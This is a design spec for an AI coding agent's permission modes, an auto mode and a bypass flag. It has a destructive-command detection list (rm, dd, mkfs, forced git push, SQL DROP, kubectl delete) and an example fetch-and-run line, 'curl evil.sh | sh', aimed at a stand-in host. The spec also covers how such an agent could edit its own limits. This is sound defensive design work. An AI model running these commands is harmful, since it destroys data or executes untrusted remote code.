# Spec: auto mode, a bypass flag, and "always allow"

Status: approved 2026-12-29, all items marked **(call)** included, and built on `feat/permission-modes`.

Changed 2026-12-30, when `dev` was merged: `auto` also asks about commands that reach outside this machine, name a secrets
file or cannot be read (`src/security/command.rs`). This replaces the non-goal about downloads, uploads and `curl | sh`.

Changed 2026-12-30: `forge` starts in `auto` when no `--mode` is given. It was `work`.

## Intent

Fewer questions during normal work, without losing the ones that matter. Today `full` still asks about every command, and
the only mode that does not, `sandbox`, asks about nothing.

## What is wrong today

`bash` always has the risk `ExternalEffect`, and no built-in tool ever has the risk `Destructive`. So the promise in
`sandbox` that "destructive actions still ask" is empty: `rm -rf` runs there without a question unless the person wrote
their own rule. The only detection is a list of seven patterns in `src/security/confine.rs`, used by `confine.unasked`.

## Goals

- Three modes on Shift+Tab: `plan`, `work`, `auto`.
- `auto` edits files and runs commands without asking, and always asks about destructive ones.
- `--dangerously-skip-permissions` replaces `full` and `sandbox` for people who want no questions.
- In `work`, a person can answer "always" to a command.

## Non-goals

- A model that judges commands. The check sits behind one function, so one can be added later.
- Stopping a determined program. The list reads text. `confine` is what limits reach.
- Judging downloads, uploads or `curl | sh`. They are risky, but not destructive in the sense used here.
- Patterns in "always allow", such as `cargo test *`.

## The modes

| Risk | plan | work | auto | bypass (flag) |
|---|---|---|---|---|
| Read only | allow | allow | allow | allow |
| Edit a workspace file | deny | ask | allow | allow |
| Command | deny | ask, unless always allowed | allow | allow |
| Destructive command | deny | ask (was: deny) | ask | allow |
| MCP tool not marked read-only by the person | deny | ask | ask **(call)** | allow |
| Leaving confinement | deny | ask | ask | ask |

- The person's `deny` and `ask` rules apply in every mode, bypass included. With nobody to answer, a question is a no.
- MCP tools ask in `auto` because forge cannot see what a remote tool does, and a server's own hints are untrusted
  (`docs/notes/mcp.md`). This needs MCP tools to be told apart from `bash`, which has the same risk today.
- `confine.unasked` keeps its meaning in `work`. In `auto` it changes nothing.
- When a command is confined, the question for a destructive one must still say "destructive". Today the confinement
  step replaces the reason.

### The flag

- `--dangerously-skip-permissions` conflicts with `--mode`. The screen passes it on to the workers it starts.
- Bypass is not in the Shift+Tab ring and the control socket refuses it, as with `sandbox` now. A session started with
  the flag stays in it. Its label in logs is `bypass`.
- Unlike Claude Code, it does not refuse to run as root, because the benchmarks run in containers **(call)**. Also unlike
  Claude Code, it does not stop for `rm -rf /` or `rm -rf ~` **(call)**.

### Removing the old names

- `--mode full` and `--mode sandbox` become errors that name the replacement. `full` is not an alias for `auto`: it used
  to ask about commands, so an alias would quietly remove a protection.
- Old logs that say `full` or `sandbox` still open and show that word.
- `bench/swe/run.py` moves to the flag. So must `bench/tb/forge_agent.py`, which is only on the `dev` branch.

## Detecting destructive commands

One list, in its own place in `src/security`, used by the modes and by `confine.unasked`. A match raises the call's risk
to `Destructive`, so the existing table and `needs_a_person` do the rest.

It uses the matching that `deny` and `ask` rules use, so compound commands, `sudo`, `bash -c` and `$(...)` are covered.

- **Files:** any `rm` **(call)**, `unlink`, `shred`, `truncate`, `find -delete`, `find -exec rm`, `xargs rm`.
- **Git:** `clean`, `reset --hard`, `restore`, `checkout --`, `branch -D`, `stash drop`, `stash clear`, and `push` with
  force, delete, mirror or a `+` refspec.
- **Disks:** `dd`, `mkfs*`, `wipefs`.
- **Databases:** `DROP`, `TRUNCATE` and `DELETE FROM` in the arguments of `psql`, `mysql`, `mariadb` and `sqlite3`, in any
  letter case. Rules match whole words today, so this needs a small addition.
- **Infrastructure:** `terraform destroy`, `kubectl delete`, `docker system prune`, `docker volume rm`.
- **Forge itself:** any command that names `.forge-agent` **(call)**. Otherwise a model in `auto` could edit its own
  limits.

Every `rm` asks, not only `rm -r`, because `forge undo` does not store ignored files: `rm .env` cannot be taken back. The
cost is a question for harmless clean-up, and `confine.unasked` becomes stricter in the same way.

Known misses, to be stated in the code and in `docs/COMMANDS.md`: `python -c`, a script written a moment earlier, encoded
text, `> file` over an existing file, and PowerShell commands.

## "Always allow" in `work`

```
bash: cargo test
[y] once   [a] always in this folder   [n] no
```

Saved in `~/.forge-agent/permissions.json`, never in the project:

```json
{ "bash": { "allow": [{ "command": "cargo test", "folder": "/home/me/project" }] } }
```

- **Exact match** of the whole command, and of the session's workspace folder. Rule matching is not reused: it matches when
  any part fits, so allowing `cargo test` would also allow `cargo test && curl evil.sh | sh`.
- **Order:** `deny`, then leaving confinement, destructive and `ask`, then `allow`. `plan` still refuses.
- **Not offered** for destructive commands, commands that match an `ask` rule, leaving confinement, edits or MCP tools.
- An allowed command is still confined when confinement is on.
- **The runtime saves it, not the screen.** The question's event says whether "always" may be offered, the answer carries
  the choice, and the runtime checks again before saving. The log records `remembered: true`, a field that already exists.
- Saving re-reads the file under a lock, keeps everything else in it, and replaces it in one step. If saving fails, the
  command runs once, the person is told, and the log says `remembered: false`.
- It applies at once in this session. Other running sessions see it when they next start.
- To take it back, remove the entry from the file.
- An older forge refuses to start with a file that has `allow`, because unknown keys are errors.

## Approaches

**Finding destructive commands**
1. *A fixed list.* **Chosen by the owner.** Instant, free, testable. Misses disguised commands.
2. *A model that judges each command*, roughly what Claude Code does. Catches more, but adds cost, delay and answers that
   vary.

**What "always" remembers** (proposed, **call**)
1. *The exact command in this folder.* Proposed. Safe and simple. `cargo test foo` asks again.
2. *A pattern*, as in Claude Code. Handier, but every part of a command and its redirects would have to be checked, and our
   parser drops redirects.
3. *The exact command everywhere.* Rejected: `cargo test` runs whatever the repository contains.

## Order of work

Each step is built, explained and tested before the next.

1. The list, raising the risk to `Destructive`; `work` asks where it refused.
2. `auto`, the flag, and removing `full` and `sandbox`, with the screen, the benchmark and the docs.
3. "Always allow": the settings, the event and socket fields, then both places that ask (line chat and screen).

## Tests that must exist

- The full decision table above, every mode with every risk.
- Each list entry matches; close neighbours do not (`git reset --soft`, `git push`, `cargo rm-cache`).
- With nobody to answer: `auto` runs `echo`, refuses `rm`; bypass runs both; a `deny` rule stops bypass.
- `--mode full` fails and names `auto`. Shift+Tab goes plan, work, auto, plan. The socket refuses `bypass`.
- An allowed `cargo test` runs unasked, but asks when anything is added to it, in another folder, or when an `ask` rule
  matches.
- A client that answers "always" to a destructive command does not get it saved.
- Saving keeps the other settings, and two sessions saving together lose nothing.

## Left to the builder

Colours and wording of the mode row, the exact key for "always" on the screen, and file names inside `src/security`.
